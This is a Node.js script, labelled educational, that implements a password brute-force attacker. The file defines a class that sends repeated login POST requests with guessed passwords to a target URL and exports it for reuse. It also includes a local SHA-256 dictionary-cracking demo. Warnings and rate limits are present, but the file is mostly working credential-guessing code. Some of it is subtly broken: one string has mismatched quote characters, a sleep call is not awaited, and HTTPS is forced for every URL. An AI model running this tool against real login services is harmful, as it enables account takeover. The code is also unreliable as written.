/**
 * EDUCATIONAL EXAMPLE: Brute Force Password Cracking Concept
 * 
 * WARNING: Only use on systems you OWN or have WRITTEN PERMISSION to test.
 * Unauthorized access is ILLEGAL.
 */

const crypto = require('crypto');
const https = require('https');
const http = require('http');

class BruteForceAttacker {
    constructor(targetUrl, username, wordlistPath) {
        this.targetUrl = targetUrl;
        this.username = username;
        this.wordlistPath = wordlistPath;
        this.attempts = 0;
        this.found = false;
        this.delay = 1000; // Delay between requests (ms) - respect rate limits
        this.maxAttempts = 10000; // Safety limit
    }

    // Generate common password variations
    generatePasswordVariations(basePassword) {
        const variations = [];
        const numbers = ['0', '1', '2', '3', '123', '1234', '!', '@', '#', '$'];
        
        variations.push(basePassword);
        variations.push(basePassword.toUpperCase());
        variations.push(basePassword.charAt(0).toUpperCase() + basePassword.slice(1));
        
        numbers.forEach(suffix => {
            variations.push(basePassword + suffix);
            variations.push(basePassword.toUpperCase() + suffix);
        });
        
        return variations;
    }

    // Simulated hash comparison (for demo)
    checkHash(password, targetHash, algorithm = 'sha256') {
        const hash = crypto.createHash(algorithm).update(password).digest('hex');
        return hash === targetHash;
    }

    // HTTP request to attempt login
    async attemptLogin(password) {
        return new Promise((resolve, reject) => {
            const data = JSON.stringify({
                username: this.username,
                password: password
            });

            const url = new URL(this.targetUrl);
            const options = {
                hostname: url.hostname,
                port: url.port || (url.protocol === 'https:' ? 443 : 80),
                path: url.pathname,
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'Content-Length': data.length,
                    'User-Agent': 'Mozilla/5.0 (Educational Script)'
                },
                timeout: 5000
            };

            const req = https.request(options, (res) => {
                let body = '';
                res.on('data', chunk => body += chunk);
                res.on('end', () => {
                    resolve({
                        success: res.statusCode === 200 && !body.includes('invalid'),
                        statusCode: res.statusCode,
                        body: body
                    });
                });
            });

            req.on('error', reject);
            req.on('timeout', () => { req.destroy(); reject(new Error('Timeout')); });
            req.write(data);
            req.end();
        });
    }

    // Main brute force loop with rate limiting
    async startBruteForce(passwordList) {
        console.log(`🔓 Starting brute force attack...`);
        console.log(`🎯 Target: ${this.targetUrl}`);
        console.log(`👤 Username: ${this.username}`);
        console.log(`📝 Passwords to try: ${passwordList.length}`);
        console.log('⚠️  REMEMBER: Only use on authorized systems!\n');

        for (let i = 0; i < passwordList.length && !this.found; i++) {
            const password = passwordList[i];
            this.attempts++;

            // Safety check
            if (this.attempts > this.maxAttempts) {
                console.log('❌ Max attempts reached - stopping for safety');
                break;
            }

            process.stdout.write(`\r⏳ Attempt ${this.attempts}/${passwordList.length}: "${password}"`);

            try {
                const result = await this.attemptLogin(password);
                
                if (result.success) {
                    this.found = true;
                    console.log(`\n\n✅ PASSWORD FOUND: "${password}"`);
                    console.log(`   Attempts: ${this.attempts}`);
                    return password;
                }

                // Check for account lockout
                if (result.statusCode === 429 || result.body.includes('locked')) {
                    console.log('\n⚠️  Account locked or rate limited - stopping');
                    break;
                }
            } catch (error) {
                console.log(`\n⚠️  Error: ${error.message}`);
            }

            // Rate limiting delay
            await this.sleep(this.delay);
        }

        if (!this.found) {
            console.log('\n❌ Password not found in list');
        }
        return null;
    }

    sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }
}

// ============================================
// DEMONSTRATION MODE (Local hash cracking)
// ============================================
function demonstrateLocalCracking() {
    console.log('='.repeat(50));
    console.log('EDUCATIONAL DEMO: Local Hash Cracking');
    console.log('='.repeat(50));
    
    const attacker = new BruteForceAttacker('', '', '');
    
    // Create a "target" hash for demo
    const targetPassword = 'Secret123!';
    const targetHash = crypto.createHash('sha256').update(targetPassword).digest('hex');
    console.log(`\nTarget Hash (SHA-256): ${targetHash}`);
    console.log('(In real scenario, you wouldn\'t know the original password)\n`);

    // Common passwords list (tiny sample for demo)
    const commonPasswords = [
        'password', '123456', 'admin', 'letmein', 'welcome',
        'monkey', 'dragon', 'master', 'qwerty', 'login',
        'password123', 'admin123', 'root', 'toor',
        'Secret123', 'Secret123!', 'secret', 'Secret'
    ];

    console.log('Trying common passwords...\n');
    
    for (const pwd of commonPasswords) {
        attacker.attempts++;
        process.stdout.write(`\rAttempt ${attacker.attempts}: "${pwd}"`);
        
        if (attacker.checkHash(pwd, targetHash)) {
            console.log(`\n\n✅ CRACKED! Password is: "${pwd}"`);
            console.log(`Found in ${attacker.attempts} attempts`);
            return;
        }
        
        // Small delay to simulate processing
        attacker.sleep(100);
    }
    
    console.log('\n❌ Not found in this small list');
}

// Run demonstration
demonstrateLocalCracking();

// Export for module use
module.exports = { BruteForceAttacker };
